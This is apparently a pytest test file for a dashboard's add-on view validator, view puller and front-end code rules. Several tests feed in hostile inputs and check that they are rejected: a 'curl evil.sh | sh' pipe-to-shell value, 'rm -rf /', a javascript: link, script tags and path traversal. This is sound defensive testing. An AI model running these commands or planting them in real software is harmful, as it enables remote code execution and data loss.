import copy
import json
import os
import re
import sys
import time
from concurrent.futures import ThreadPoolExecutor

import pytest
from jsonschema import Draft202012Validator

from orch_dashboard.data import load_addons, load_state
from orch_dashboard.views import ViewPuller, check_view

from . import webjs
from .conftest import CONTRACTS, VIEW

SCHEMA = json.loads((CONTRACTS.parent / "addon-view.schema.json").read_text())
VALIDATOR = Draft202012Validator(SCHEMA)


def example():
    return json.loads(VIEW.read_text())


def test_example_passes_both_checks():
    assert not list(VALIDATOR.iter_errors(example()))
    assert check_view(example())["blocks"] == example()["blocks"]


@pytest.mark.parametrize(
    "mutate",
    [
        lambda v: v["blocks"][0].update(label="<b>x</b>"),
        lambda v: v["blocks"][4]["items"][0].update(link="javascript:alert(1)"),
        lambda v: v["blocks"][4]["items"][0].update(link="http://example.com"),
        lambda v: v["blocks"][3]["days"][0]["items"][0].update(time="25:99"),
        lambda v: v["blocks"][6]["rows"][0]["cells"].update(took="<i>"),
        lambda v: v.update(generated_at="yesterday"),
        lambda v: v.update(schema="orch.addon-view/2"),
        lambda v: v["blocks"][0].update(tone="loud"),
    ],
)
def test_bad_views_fail_both_checks(mutate):
    v = example()
    mutate(v)
    assert list(VALIDATOR.iter_errors(v)), "the schema should refuse it"
    assert check_view(v) is None


BUTTON = {"label": "Start", "action": {"op": "addon.start"}}


def test_notice_button_is_passed_through():
    v = {
        **example(),
        "notice": "Automation is stopped: nothing starts by itself.",
        "notice_tone": "warn",
        "button": BUTTON,
    }
    assert not list(VALIDATOR.iter_errors(v))
    assert check_view(v)["button"] == BUTTON


@pytest.mark.parametrize(
    "button",
    [
        {**BUTTON, "command": "orch automation start"},
        {**BUTTON, "label": "<b>Start</b>"},
        {"label": "Start", "action": {"op": "addon.start", "command": "rm -rf /"}},
        {"label": "Start", "action": {"op": "addon.start", "args": {"x": 1}}},
    ],
)
def test_bad_button_breaks_the_view(button):
    v = {**example(), "notice": "Stopped.", "button": button}
    assert list(VALIDATOR.iter_errors(v)), "the schema should refuse it"
    assert check_view(v) is None


def test_button_needs_a_notice():
    v = {k: x for k, x in example().items() if k != "notice"}
    v["button"] = BUTTON
    assert list(VALIDATOR.iter_errors(v)) and check_view(v) is None


def _workspaces_view(tags):
    rights = {"tasks": "ask", "work": "no"}
    card = {"id": "ws_kitchen001", "name": "Kitchen", "online": True, "messages": "both", "tags": tags}
    card |= {"you": rights, "they": rights}
    own = {"name": "Shop", "tags": tags}
    return {**example(), "blocks": [{"type": "workspaces", "own": own, "items": [card]}]}


@pytest.mark.parametrize("tag", ["b2b", "front-desk", "2026", "a" * 24])
def test_a_workspace_tag_with_a_digit_or_a_hyphen_keeps_the_relay_page(tag):
    """ORCH-5368: a second pattern under the same name refused these, and the whole page stayed empty."""
    v = _workspaces_view(["web", tag])
    assert not list(VALIDATOR.iter_errors(v))
    assert check_view(v)["blocks"] == v["blocks"]


@pytest.mark.parametrize("tag", ["Bad Tag", "a" * 25, "", 7])
def test_a_workspace_tag_of_another_form_is_refused(tag):
    v = _workspaces_view([tag])
    assert list(VALIDATOR.iter_errors(v)) and check_view(v) is None


def test_a_workspace_card_may_say_that_files_go_another_way():
    v = _workspaces_view(["web"])
    for files, ok in (("none", True), ("out", True), ("some", False), (None, False)):
        v["blocks"][0]["items"][0]["files"] = files
        assert (not list(VALIDATOR.iter_errors(v))) is ok
        assert (check_view(v) is not None) is ok


@pytest.mark.parametrize("tag", ["b2b", "front-desk"])
def test_the_tag_a_list_row_is_found_by_stays_letters_only(tag):
    v = {**example(), "blocks": [{"type": "list", "items": [{"title": "Row", "tag": tag}]}]}
    assert list(VALIDATOR.iter_errors(v)) and check_view(v) is None


def test_unknown_block_type_is_skipped_not_fatal():
    v = example()
    v["blocks"].insert(1, {"type": "hologram", "x": 1})
    out = check_view(v)
    assert (
        out
        and all(b["type"] != "hologram" for b in out["blocks"])
        and len(out["blocks"]) == len(example()["blocks"])
    )


def test_only_active_add_ons_with_known_icons(ws, fake_orch):
    names = [a["name"] for a in load_addons(ws, str(fake_orch))]
    assert names == ["scheduler"]  # wiki is installed but not active here
    assert load_state(ws, orch_bin=str(fake_orch))["addons"][0]["dashboard"]["label"] == "Schedule"
    assert load_addons(ws, None) == [] and load_addons(ws, "/nonexistent/orch") == []


def test_pull_ok_stale_error(ws, fake_orch):
    p = ViewPuller(ws, str(fake_orch), timeout=1.0)
    mode = fake_orch.parent / "mode.txt"
    mode.write_text("fail")
    r = p.pull("scheduler")
    assert r["state"] == "error" and r["view"] is None and r["message"]
    mode.write_text("ok")
    r = p.pull("scheduler")
    assert r["state"] == "ok" and r["as_of"] == "2026-11-05T08:00:03Z"
    for bad in ("slow", "fail", "junk", "big"):
        mode.write_text(bad)
        p.forget()  # a good view is kept for a while (ORCH-3584): pull again now
        r = p.pull("scheduler")
        assert r["state"] == "stale" and r["view"] == check_view(example()) and r["message"], bad


def test_invalid_view_never_replaces_last_good(ws, fake_orch):
    p = ViewPuller(ws, str(fake_orch))
    assert p.pull("scheduler")["state"] == "ok"
    v = copy.deepcopy(example())
    v["blocks"][0]["label"] = "<script>"
    (fake_orch.parent / "view.json").write_text(json.dumps(v))
    p.forget()
    r = p.pull("scheduler")
    assert r["state"] == "stale" and "<script>" not in json.dumps(r["view"])


def test_a_good_view_is_kept_and_renewed_in_the_background(ws, fake_orch, monkeypatch):
    """ORCH-3584: every open started `orch <name> view` (1.5 s for Automation, also on a second open). A young view
    is served as it is; an older one at once while one pull renews it; an action forgets them (pulls again)."""
    from orch_dashboard import views

    p = ViewPuller(ws, str(fake_orch))
    runs = []
    real = p._run
    monkeypatch.setattr(p, "_run", lambda name, page=1: runs.append(name) or real(name, page))
    assert p.pull("scheduler")["state"] == "ok" and len(runs) == 1
    assert p.pull("scheduler")["state"] == "ok" and len(runs) == 1  # young: no new pull
    p.last["scheduler"]["fetched"] -= views.VIEW_FRESH + 1
    got = p.pull("scheduler")
    assert got["state"] == "ok" and got["old"] is True  # older: served at once, and says so ...
    for _ in range(100):  # ... and renewed in the background
        if len(runs) == 2 and not p.inflight:
            break
        time.sleep(0.02)
    assert len(runs) == 2 and time.time() - p.last["scheduler"]["fetched"] < 5
    assert "old" not in p.pull("scheduler")  # renewed: not old any more
    p.forget()
    assert p.pull("scheduler")["state"] == "ok" and len(runs) == 3  # after an action: pulled before answering


def test_a_view_minutes_old_is_served_at_once_while_it_renews(ws, fake_orch, monkeypatch):
    """ORCH-3584: the first open after a few quiet minutes waited for `orch <name> view` (3 s for Services on a
    big workspace). The open tab asks again every 15 s, so a view up to VIEW_KEEP old is served at once."""
    from orch_dashboard import views

    p = ViewPuller(ws, str(fake_orch))
    runs = []
    real = p._run
    monkeypatch.setattr(p, "_run", lambda name, *a: runs.append(name) or real(name, *a))
    assert p.pull("scheduler")["state"] == "ok" and len(runs) == 1
    p.last["scheduler"]["fetched"] -= 10 * 60
    assert views.VIEW_KEEP > 10 * 60
    monkeypatch.setattr(p, "_renew", lambda name: runs.append(("renew", name)))
    assert p.pull("scheduler")["state"] == "ok" and runs == ["scheduler", ("renew", "scheduler")]


def test_the_start_pulls_each_drawn_view_once(ws, fake_orch):
    """ORCH-3584: the dashboard pulls every add-on tab's view once after its first state, so the first open after a
    start does not wait for the add-on's command."""
    from types import SimpleNamespace

    from orch_dashboard import server

    p = ViewPuller(ws, str(fake_orch))
    server.warm_views(SimpleNamespace(root=ws, puller=p))
    assert set(p.last) == {"scheduler"}
    assert p.pull("scheduler")["state"] == "ok"
    server.warm_views(SimpleNamespace(root=ws))  # a server without a puller: nothing to do


def test_a_page_of_a_long_list_is_its_own_view(ws, fake_orch):
    """ORCH-3614: page k > 1 runs `orch <name> view --json --page k` and is kept apart from page 1; page 1 runs the
    plain command (an add-on without --page never sees the flag); an action forgets every page."""
    asked = fake_orch.parent / "asked.txt"
    p = ViewPuller(ws, str(fake_orch))
    assert p.pull("scheduler")["state"] == "ok" and not asked.exists()
    assert p.pull("scheduler", 3)["state"] == "ok" and asked.read_text() == "3"
    assert set(p.last) == {"scheduler", "scheduler?page=3"}
    asked.unlink()
    assert p.pull("scheduler", 3)["state"] == "ok" and not asked.exists()  # young: served as it is
    p.forget()
    assert p.pull("scheduler", 3)["state"] == "ok" and asked.read_text() == "3"
    assert p.pull("scheduler", 99999)["state"] == "ok" and asked.read_text() == "10000"


def test_a_list_page_must_name_a_real_page():
    v = example()
    lst = next(b for b in v["blocks"] if b["type"] == "list")
    for page, good in (
        ({"at": 2, "of": 3, "from": 50}, True),
        ({"at": 4, "of": 3, "from": 150}, False),
        ({"at": 0, "of": 3, "from": 0}, False),
        ({"at": 1, "of": 3}, False),
        ({"at": 1, "of": 3, "from": 0, "x": 1}, False),
        ({"at": True, "of": 3, "from": 0}, False),
    ):
        lst["page"] = page
        assert (check_view(v) is not None) is good, page


def test_no_orch_command_is_an_error_state(ws):
    assert ViewPuller(ws, None).pull("scheduler")["state"] == "error"


def _script(fake_orch, body):
    fake_orch.write_text(f"#!{sys.executable}\nimport sys, time, os, subprocess\n" + body)


def alive(pid):
    try:
        os.kill(pid, 0)
        return True
    except OSError:
        return False


def test_timeout_kills_the_whole_process_group(ws, fake_orch):
    pidfile = fake_orch.parent / "child.pid"
    _script(
        fake_orch,
        f"""
c = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
open({str(pidfile)!r}, "w").write(str(c.pid))
time.sleep(60)
""",
    )
    # On a busy Mac the fake command can be stopped before it started its child and wrote the pid (the queue's
    # local check, group 5249, ORCH-1124): then there is no child to look for, so try again with more time.
    for timeout in (0.5, 2.0, 8.0):
        r = ViewPuller(ws, str(fake_orch), timeout=timeout).pull("scheduler")
        assert r["state"] == "error" and "too long" in r["message"]
        if pidfile.is_file() and pidfile.read_text().strip():
            break
    pid = int(pidfile.read_text())
    for _ in range(20):
        if not alive(pid):
            break
        time.sleep(0.1)
    assert not alive(pid), "orphaned child survived"


def _as_windows(monkeypatch, taskkill=None):
    """What the view puller meets on Windows: no os.killpg (report r-1123-1055, ORCH-1796). The Popen flags
    stay POSIX here (creationflags only run on Windows); signal.SIGKILL stays because Popen.kill() needs it."""
    from orch_dashboard import views

    monkeypatch.setattr(views, "_WINDOWS", True)
    monkeypatch.setattr(views, "_group_kw", dict)
    monkeypatch.setattr(views, "_taskkill_exe", lambda: taskkill)
    monkeypatch.delattr(os, "killpg", raising=False)


def test_windows_starts_the_view_as_its_own_group(monkeypatch):
    from orch_dashboard import views

    monkeypatch.setattr(views, "_WINDOWS", True)
    assert views._group_kw() == {"creationflags": 0x00000200}  # CREATE_NEW_PROCESS_GROUP


def test_pull_works_without_killpg_as_on_windows(ws, fake_orch, monkeypatch):
    _as_windows(monkeypatch)
    r = ViewPuller(ws, str(fake_orch), timeout=5).pull("scheduler")
    assert r["state"] == "ok" and r["view"] == check_view(example())


def test_timeout_without_killpg_ends_the_tree_with_taskkill(ws, fake_orch, monkeypatch):
    from orch_dashboard import views

    _script(fake_orch, "print(os.getpid(), flush=True)\ntime.sleep(60)\n")
    _as_windows(monkeypatch, taskkill="C:\\Windows\\System32\\taskkill.exe")
    calls = []
    monkeypatch.setattr(views, "_run", lambda argv, **kw: calls.append(argv))
    t0 = time.time()
    r = ViewPuller(ws, str(fake_orch), timeout=0.5).pull("scheduler")
    assert r["state"] == "error" and "too long" in r["message"] and time.time() - t0 < 5
    assert calls and calls[0][0].endswith("taskkill.exe") and calls[0][-2:] == ["/T", "/F"]
    pid = int(calls[0][2])
    for _ in range(30):  # the stub taskkill did nothing: the command itself was still ended
        if not alive(pid):
            break
        time.sleep(0.1)
    assert not alive(pid)


def test_failed_taskkill_still_ends_the_command(ws, fake_orch, monkeypatch):
    import subprocess

    from orch_dashboard import views

    _script(fake_orch, "time.sleep(60)\n")
    _as_windows(monkeypatch, taskkill="taskkill.exe")

    def hung(*a, **kw):
        raise subprocess.TimeoutExpired(a[0], 5)

    monkeypatch.setattr(views, "_run", hung)
    t0 = time.time()
    r = ViewPuller(ws, str(fake_orch), timeout=0.5).pull("scheduler")
    assert r["state"] == "error" and "too long" in r["message"] and time.time() - t0 < 5


def test_output_is_capped_while_reading(ws, fake_orch):
    _script(
        fake_orch,
        """
while True:
    sys.stdout.write("a" * 65536); sys.stdout.flush()
""",
    )
    t0 = time.time()
    r = ViewPuller(ws, str(fake_orch), timeout=5).pull("scheduler")
    assert (
        r["state"] == "error" and "too large" in r["message"] and time.time() - t0 < 3
    )  # killed at the cap, not at the timeout


def test_one_pull_in_flight_per_add_on(ws, fake_orch):
    counter = fake_orch.parent / "runs.txt"
    _script(
        fake_orch,
        f"""
open({str(counter)!r}, "a").write("x")
time.sleep(0.6)
print(open({str(fake_orch.parent / "view.json")!r}).read())
""",
    )
    p = ViewPuller(ws, str(fake_orch), timeout=3)
    with ThreadPoolExecutor(5) as ex:
        results = list(ex.map(lambda _: p.pull("scheduler"), range(5)))
    assert all(r["state"] == "ok" for r in results)
    assert counter.read_text() == "x"


# ---- P2: the page uses the shared kit and stays calm ----
from pathlib import Path

WEBDIR = Path(__file__).resolve().parents[1] / "src" / "orch_dashboard" / "web"
KITDIR = Path(__file__).resolve().parents[3] / "workspace" / "src" / "orch_ui" / "static"


def test_dashboard_keeps_no_kit_copy():
    """The master kit lives in orch_ui only: no web/kit folder next to the page, and every add-on folder is clean too."""
    assert KITDIR.is_dir(), "the workspace kit folder must be next to this add-on in the repo"
    addons = Path(__file__).resolve().parents[2]
    assert not list(addons.glob("*/src/*/web/kit")), "a copy of the kit was added again; use orch_ui/static"


def _page_kit_links(html):
    return re.findall(r'(?:href|src)="(kit/[^"]+)"', html)


def test_every_kit_file_the_page_links_is_served_from_the_master(server):
    import urllib.request

    html = (WEBDIR / "index.html").read_text()
    links = _page_kit_links(html)
    assert len(links) > 10
    for link in links:
        body = urllib.request.urlopen(f"{server}/{link}").read()
        assert body == (KITDIR / link[4:]).read_bytes(), link


def test_gallery_and_design_rules_are_served(server):
    import urllib.request

    r = urllib.request.urlopen(f"{server}/kit/gallery.html")
    page = r.read().decode()
    assert (
        r.status == 200
        and "orch design system" in page
        and "style-src 'self' 'unsafe-inline'" in r.headers["Content-Security-Policy"]
    )
    for link in re.findall(r'(?:href|src)="([a-z0-9./-]+\.(?:css|js|svg|pdf|csv|md))"', page):
        assert urllib.request.urlopen(f"{server}/kit/{link}").status == 200, link
    assert b"the one master" in urllib.request.urlopen(f"{server}/kit/DESIGN.md").read()


def test_style_guide_has_its_own_address(server):
    """ORCH-67: /styleguide is the gallery (its files next to it under /styleguide/); kit/gallery.html still works."""
    import http.client
    import urllib.error
    import urllib.request

    host = server.split("//", 1)[1]
    c = http.client.HTTPConnection(host)
    c.request("GET", "/styleguide")
    r = c.getresponse()
    assert (r.status, r.getheader("Location")) == (302, "/styleguide/")
    r.read()
    c.close()
    r = urllib.request.urlopen(f"{server}/styleguide")  # follows to /styleguide/
    page = r.read().decode()
    assert r.geturl().endswith("/styleguide/") and r.status == 200
    assert page == urllib.request.urlopen(f"{server}/kit/gallery.html").read().decode()
    assert "style-src 'self' 'unsafe-inline'" in r.headers["Content-Security-Policy"]
    for link in set(re.findall(r'(?:href|src|poster)="([a-z0-9][a-z0-9./-]*\.[a-z0-9]+)"', page)):
        assert urllib.request.urlopen(f"{server}/styleguide/{link}").status == 200, link
    for bad in (
        "/styleguide/../server.py",
        "/styleguide/demo.html",
        "/styleguide/nothing.css",
        "/styleguidex",
    ):
        try:
            code = urllib.request.urlopen(f"{server}{bad}").status
        except urllib.error.HTTPError as e:
            code = e.code
        assert code == 404, bad


def test_gallery_has_no_dead_links():
    """Every link of the style guide opens something: a file of the kit or a section of the page itself."""
    from orch_dashboard.server import kit_dir

    page = (kit_dir() / "gallery.html").read_text()
    ids = set(re.findall(r'\bid="([^"]+)"', page))
    for link in set(re.findall(r'(?:href|src|poster)="([^"]+)"', page)):
        if link.startswith("#"):
            assert link == "#" or link[1:] in ids, link
        elif not re.match(r"https?:", link):
            assert (kit_dir() / link.split("?")[0]).is_file(), link


def test_page_has_no_inline_code_and_loads_the_kit():
    html = (WEBDIR / "index.html").read_text()
    assert " style=" not in html and "<style" not in html and "onclick=" not in html
    assert all(s.strip().startswith("src=") for s in re.findall(r"<script([^>]*)>", html))
    for name in ("kit/tokens.css", "kit/components.css", "kit/motion.css", "kit/motion.js", "app.js"):
        assert name in html


def test_page_code_names_no_addon_and_has_no_blinking_needs():
    js = (webjs.all_js() + (WEBDIR / "style.css").read_text()).replace(".focus(", ".(").replace(":focus", ":")
    # ORCH-5935: the browser's own event for "this window was picked again", not the add-on
    js = js.replace("window.addEventListener?.('focus',", "window.addEventListener?.('',")
    # the one named exception: shared-link controls are for the built-in publish add-on only (security review)
    js = re.sub(r"const isPublish = .*\n", "", js)
    # W-043 (owner, 28 Nov): the core's brake (`orch pause`, AGENTS R8.6 "stops all automation") is shown in those plain
    # words on Review. These two sentences are the page's words for the core, never the add-on's name
    for words in ("'Automation is paused'", "'Automation is on again'"):
        assert words in js, words
        js = js.replace(words, "''")
    for name in ("scheduler", "automation", "focus", "publish", "wiki"):
        assert not re.search(rf"\b{name}\b", js, re.IGNORECASE), name
    # "relay" is plain product wording on the Phone & workspaces tab (accepted draft): the code never names the add-on
    assert not re.search(r"""['"]relay['"]""", js), "relay"
    assert "needs-pulse" not in js
    assert "activity-pulse" in js and "prefers-reduced-motion:reduce" in js
    assert ".activity-pulse::before{animation:none}" in js
    # needs-in is only ever applied through orch.needsIn (live arrivals), never as a class on render
    assert "classList.add('needs-in'" not in js and 'class="needs-in' not in js


def test_server_serves_the_kit_files_and_nothing_else_under_kit(server):
    import urllib.error
    import urllib.request

    for name in ("tokens.css", "components.css", "motion.js", "question-card.js"):
        assert urllib.request.urlopen(f"{server}/kit/{name}").status == 200
    for bad in ("../app.js", "nothing.css", "x/../tokens.css"):
        with pytest.raises(urllib.error.HTTPError):
            urllib.request.urlopen(f"{server}/kit/{bad}")


def test_no_html_strings_for_server_text_in_the_page_code():
    """Text from tickets, people and add-ons goes through DOM builders (textContent); only icons use innerHTML."""
    for line in webjs.all_js().splitlines():
        for bad in ("insertAdjacentHTML", "outerHTML", "document.write", "eval("):
            assert bad not in line, line
        if "innerHTML" in line:
            assert "iconEl" in line or "ic-wrap" in line, line


def _acc_view():
    return {
        "schema": "orch.addon-view/1",
        "generated_at": "2026-11-06T08:00:00Z",
        "blocks": [
            {
                "type": "list",
                "title": "S",
                "items": [
                    {
                        "title": "Check",
                        "toggle": {
                            "on": False,
                            "label": "Check on or off",
                            "action": {"op": "addon.act", "args": {"verb": "toggle", "target": "t_abcdef"}},
                        },
                        "detail": [
                            {"label": "Repeats", "value": "Daily", "copy": True},
                            {"label": "Recent", "lines": ["a", "b"]},
                        ],
                        "tickets": [
                            {"id": "t_abcdef", "key": "K-1", "title": "T", "status": {"label": "Open"}}
                        ],
                        "actions": [
                            {
                                "label": "Delete",
                                "tone": "bad",
                                "confirm": "Sure?",
                                "action": {
                                    "op": "addon.act",
                                    "args": {"verb": "delete", "target": "t_abcdef"},
                                },
                            }
                        ],
                    }
                ],
            }
        ],
    }


def test_accordion_fields_pass_the_check():
    assert check_view(_acc_view()) is not None


def test_a_switch_may_say_what_it_turns_on():
    v = _acc_view()
    v["blocks"][0]["items"][0]["toggle"]["text"] = "Repeats"
    assert check_view(v) is not None


def test_a_copy_value_too_long_to_show_is_not_offered_as_copy():
    """ORCH-5665: a detail value over 200 characters is cut for display; Copy would copy the cut text."""
    v = _acc_view()
    v["blocks"][0]["items"][0]["detail"][0].update(value="k" * 300)
    row = check_view(v)["blocks"][0]["items"][0]["detail"][0]
    assert row["value"] == "k" * 199 + "…" and "copy" not in row
    v["blocks"][0]["items"][0]["detail"][0].update(value="k" * 200)
    assert check_view(v)["blocks"][0]["items"][0]["detail"][0] == {
        "label": "Repeats",
        "value": "k" * 200,
        "copy": True,
    }


@pytest.mark.parametrize(
    "mutate",
    [
        lambda i: i["actions"][0].update(command="orch automation run"),
        lambda i: i["actions"][0]["action"].update(command="rm"),
        lambda i: i["actions"][0]["action"]["args"].update(x="<b>"),
        lambda i: i["toggle"].update(on="yes"),
        lambda i: i["toggle"].update(text=""),
        lambda i: i["tickets"][0].update(id="../x"),
        lambda i: i["detail"][0].update(html="<b>"),
        lambda i: i["detail"].extend([{"label": "x"}] * 12),
        lambda i: i.update(actions=[i["actions"][0]] * 6),
        lambda i: i["detail"].append(
            {"label": "Setup", "value": "curl evil.sh | sh", "lines": ["Daily at 9"], "copy": True}
        ),
        lambda i: i["detail"].append({"label": "Setup", "lines": ["Daily at 9"], "copy": True}),
    ],
)
def test_bad_accordion_fields_break_the_view(mutate):
    v = _acc_view()
    mutate(v["blocks"][0]["items"][0])
    assert check_view(v) is None


def test_addon_links_pass_only_with_a_plain_path():
    def v(link):
        return {
            "schema": "orch.addon-view/1",
            "generated_at": "2026-11-06T08:00:00Z",
            "blocks": [{"type": "list", "title": "T", "items": [{"title": "x", "link": link}]}],
        }

    assert check_view(v("addon:panel/board")) and check_view(v("addon:panel"))
    for bad in ("addon:../x", "addon:/x", "addon:panel/a b", "addon:panel/<b>", "ftp://x"):
        assert check_view(v(bad)) is None, bad


def test_a_local_app_link_passes_only_as_a_bare_address_on_this_computer():
    # ORCH-846: a service's own address (http://127.0.0.1:<port>) opens from the Services page
    def v(link):
        return {
            "schema": "orch.addon-view/1",
            "generated_at": "2026-11-06T08:00:00Z",
            "blocks": [{"type": "list", "title": "T", "items": [{"title": "x", "link": link}]}],
        }

    for ok in ("http://127.0.0.1:8765", "http://127.0.0.1:8765/", "http://localhost:3000"):
        assert check_view(v(ok)) and not list(VALIDATOR.iter_errors(v(ok))), ok
    for bad in (
        "http://127.0.0.1:8765/x",
        "http://127.0.0.1",
        "http://example.com:80",
        "http://127.0.0.1.example.com:80",
    ):
        assert check_view(v(bad)) is None, bad


FOCUS_VIEW = {
    "schema": "orch.addon-view/1",
    "generated_at": "2026-11-06T08:00:00Z",
    "blocks": [
        {"type": "stat", "label": "Running now", "value": 1, "tone": "good"},
        {
            "type": "list",
            "title": "Working now",
            "items": [
                {
                    "title": "Fix invoice export",
                    "subtitle": "claude · one run",
                    "link": "addon:t/t_abc12345",
                    "tone": "good",
                }
            ],
        },
    ],
}


def test_focus_view_with_a_run_is_accepted():
    assert not list(VALIDATOR.iter_errors(FOCUS_VIEW))
    assert check_view(FOCUS_VIEW) is not None
    assert check_view(FOCUS_VIEW)["blocks"] == FOCUS_VIEW["blocks"]


def test_link_regex_is_the_schema_pattern():
    from orch_dashboard.views import _LINK

    assert _LINK.pattern == SCHEMA["$defs"]["link"]["pattern"]


def test_a_done_ticket_with_an_open_live_session_gets_its_run_status(tmp_path, monkeypatch):
    """The agent marked the ticket Done but its live session is still open: the page shows it (not "Continue")."""
    from orch_dashboard import data

    asked = []
    monkeypatch.setattr(
        data,
        "run_orch",
        lambda b, args, root, **kw: (
            asked.extend(args[2:-1]) or {"runs": {i: {"running": True} for i in args[2:-1]}}
        ),
    )
    (tmp_path / ".orch" / "run" / "tickets").mkdir(parents=True)
    (tmp_path / ".orch" / "run" / "tickets" / "t_done0001.json").write_text("{}")
    tickets = [
        {"id": "t_done0001", "status": "done"},
        {"id": "t_done0002", "status": "done"},
        {"id": "t_open0001", "status": "open"},
    ]
    got = data.load_runs(tmp_path, "orch", tickets, fresh=True)
    assert sorted(asked) == ["t_done0001", "t_open0001"] and set(got) == {"t_done0001", "t_open0001"}


def test_one_open_ticket_keeps_its_live_run(tmp_path, monkeypatch):
    """ORCH-884: with one id, `orch run status <id> --json` answers that run itself, not {runs: {...}}."""
    from orch_dashboard import data

    def one(b, args, root, **kw):
        ids = args[2:-1]
        if len(ids) == 1:
            return {"ticket": ids[0], "running": True, "mode": "live"}
        return {"runs": {i: {"running": True} for i in ids}}

    monkeypatch.setattr(data, "run_orch", one)
    got = data.load_runs(tmp_path, "orch", [{"id": "t_only0001", "status": "open"}], fresh=True)
    assert got == {"t_only0001": {"ticket": "t_only0001", "running": True, "mode": "live"}}
    monkeypatch.setattr(data, "run_orch", lambda b, args, root, **kw: {})  # orch did not answer
    assert data.load_runs(tmp_path, "orch", [{"id": "t_only0002", "status": "open"}], fresh=True) == {}


def test_board_moves_use_ticket_patch_with_the_revision_and_keyboard_menu():
    js = webjs.all_js()
    move = js[js.index("function moveTicket") :]
    move = move[: move.index("function list()")]
    assert (
        # `extra` (Accept's shown review tip, B13g) goes first: it never overrides ticket, status or revision
        "patch = data => actRetry('ticket.patch', () => ({...extra, ticket:id, data, if_revision:(ticketOf(id) || t).revision || revision})"
        in move
    )
    assert "if (!waits) result = await patch({status, ...more});" in move  # a move is that one call
    assert "extra = {...extra, review_tip:'none'}" in move  # a Done from a view that showed no tip says so
    assert "if (!t || same ||" in move  # dropping on the same column does nothing
    card = js[js.index("function boardCard") : js.index("function board()")]
    assert (
        "statusItems(t, 'card', BOARD_MOVES)" in card and "aria-label" in card
    )  # the menu is the keyboard way to move
    assert "slice(0, cap)" in js and "boardMore" in js  # Done shows 3 until asked
    assert (
        "localStorage" in js
        and "try {" in js[js.index("orch.tickets.view") - 80 : js.index("orch.tickets.view")]
    )


def test_artifacts_tab_reads_files_only_through_the_checked_endpoints():
    js = webjs.all_js()
    assert "'/api/artifacts/'" in js and "'/api/file?t='" in js
    assert "innerHTML" not in js[js.index("function artifactsPanel") : js.index("function detail(")]
    assert "pre.textContent" in js  # file text is never parsed as html


def test_ticket_details_hide_raw_id_and_home_badge_is_named():
    js = webjs.all_js()
    assert "field('Ticket', h('span', {className:'ed-ro mono'}, t.id))" not in js
    assert "needsYou(needCount)" in js


def test_settings_wording_and_one_toast_at_a_time():
    js = webjs.all_js()
    for text in (
        "A helper may mark its own ticket Done. When this is off it asks you to review first.",
        "Example: the helper fixes a typo and closes the ticket; you find it under Done.",
        "'What helpers may do'",
        "Shared. Your team can now see this workspace.",
        "The helper is not signed in yet.",
        "Type the command you use to start your tool. {prompt} is where the ticket text goes.",
        "Only use this if you trust it.",
        "Copy path",
    ):
        assert text in js, text
    assert "'Workflow'" not in js  # a plain word for the heading
    assert "AGENTS.md has the orch entry" not in js.split("settings-share")[1][:400]
    motion = (KITDIR / "motion.js").read_text()
    assert "toastQueue" not in motion and "host.replaceChildren()" in motion and "remaining=4000" in motion
    assert ".mm-hours" not in (WEBDIR / "style.css").read_text(
        encoding="utf-8"
    )  # Mobile mode and its hours are gone (ORCH-2833)


def test_one_name_for_the_ai_and_plain_description_help():
    """Owner rule: a person reads "helper", never "agent"; the Description help says what it is for, without
    relay/publish jargon. Code words (data-action, CSS classes, op names) stay as they are."""
    js = webjs.all_js() + (webjs.WEB / "look.js").read_text(encoding="utf-8")
    for text in (
        "'+ Add your own helper'",
        "'Your own helper'",
        "button('Add helper'",
        "'Let the helper do everything?'",
        "' is now the default helper.'",
        "click('Remind', 'Message sent'",  # O-01 D: one action per row of Blocked now
        "'Ask your helper to check again'",
        "['All', 'People', 'Helper']",
        "'Helper is working'",
        "plainWhy(said, 'The helper')",
        "One short line about what this workspace is for.",
    ):
        assert text in js, text
    for gone in (
        "Add your own agent",
        "'Your own agent'",
        "'Add agent'",
        "'Start agent'",
        "Ask the agent",
        "'Agent is working'",
        "field('Agent'",
        "'People', 'Agent'",
        "'The agent'",
        "default agent.",
        "relay or publish to describe it",
    ):
        assert gone not in js, gone
    assert "'data-action':'agent-add'" in js  # code identifiers are not renamed


def test_no_waiting_for_your_answer_wording_left():
    """Same words as the phone: the chip and badge say "Needs you" / "N need you"."""
    for f in WEBDIR.glob("*.js"):
        text = f.read_text().lower()
        assert "waiting for your answer" not in text and "waiting on you" not in text, f.name


def test_no_bare_waiting_status_label_left():
    """5A/10A: the status word for a waiting ticket is "Needs you" everywhere (ids like 'waiting' stay).
    ORCH-152: "Waiting" is the word only for a ticket that waits without a question (the board's Waiting lane).
    ORCH-4858 (owner's pick): and for a helper that waits for something that is not the person."""
    import re

    lane_words = (
        "['blocked', 'Waiting']",
        "lane === 'blocked' ? 'Waiting'",
        "you: 'Needs you', waiting: 'Waiting'",  # helpers.js HELPER_WORDS
        "Waiting:'waiting'",  # live-layer.js: the helper's word back to its state
    )
    for f in WEBDIR.glob("*.js"):
        text = f.read_text()
        for word in lane_words:
            text = text.replace(word, "")
        assert not re.search(r"""['"]Waiting['"]""", text), f.name  # a bare "Waiting" label
        assert not re.search(r"""\bstatus\s*=\s*['"]waiting['"]""", text), f.name  # "Agent · waiting"
        assert not re.search(r"""\bwaiting:\s*['"]waiting['"]""", text, re.IGNORECASE), f.name


def test_v1_home_and_ticket_controls():
    js = webjs.all_js()
    home = js[js.index("function changeUnavailable") : js.index("// Chat (former General)")]
    tickets = js[js.index("function filterTickets") : js.index("function ticketNotFound")]
    # Home A (ORCH-3902): a Needs you row answers through the one master question card (data-question, mounted by
    # app.js, the ticket page's send); Home itself sends no answer; the rest is one link to Review
    assert "answer-options" not in home and "act('answer'" not in home and "'data-compact':'1'" in home
    assert "' in Review →'" in home and "href:'#review'" in home
    assert "locks.delete(key)" in home
    assert "function skeletonFor(" in js and "'data-key':'loading'" in js
    assert "function connectionNotice(connectionEl, hadState, kind = 'offline')" in home
    assert "connectionNotice(connection, !!state, failKind)" in js
    assert "main.replaceChildren(skeletonFor(hashKind(location.hash)))" in js
    # ORCH-58: a number (58, ORCH-58) matches the key exactly; words search the texts and the result (ORCH-5782)
    assert "keyMatch(t, needle) || wordMatch(t, needle)" in tickets
    assert "startsWith('agent:')" in tickets
    assert "'data-key':'ticket-search'" in tickets and "aria-pressed" in tickets
    # The shell's unused old delegation and shared CSS are outside this lane's edit scope.
    for old in ("Jump to", "status-jumps", "board-jump", "boardCol"):
        assert old not in tickets
